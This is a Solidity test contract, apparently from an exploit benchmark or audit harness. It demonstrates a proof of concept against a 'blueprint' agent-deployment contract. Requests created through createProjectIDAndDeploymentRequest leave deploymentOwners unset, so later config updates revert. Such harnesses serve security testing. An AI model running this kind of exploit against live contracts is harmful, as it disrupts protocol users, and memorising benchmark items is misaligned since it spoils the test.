// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_351_L00_r3 is ExhibitHarness {
    address constant USER = address(0xBEEF);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(USER);

        // Normal protocol setup: enable mockToken as a payment address.
        blueprint.addPaymentAddress(address(mockToken));

        // Before probe: request created via createAgentWithToken (deploymentOwners set).
        bytes32 project1 = keccak256("project1");
        bytes32 req1 = _createAgentRequest(project1);
        _pickup(project1, req1);

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), project1, req1, "config1"
        );
        vm.startPrank(USER);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        // Attack: create deployment request via createProjectIDAndDeploymentRequest
        // which leaves deploymentOwners[requestID] unset.
        bytes32 project2 = keccak256("project2");
        vm.prank(USER);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(project2, "proposal2", "https://example.com");
        _pickup(project2, req2);

        // After probe: fresh update for req2 must revert because deploymentOwners is unset.
        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), project2, req2, "config2"
        );
        vm.startPrank(USER);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "after probe should revert");
    }

    function _createAgentRequest(bytes32 projectId) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://example.com", address(mockToken)
        );
    }

    function _pickup(bytes32 projectId, bytes32 requestID) private {
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }
}
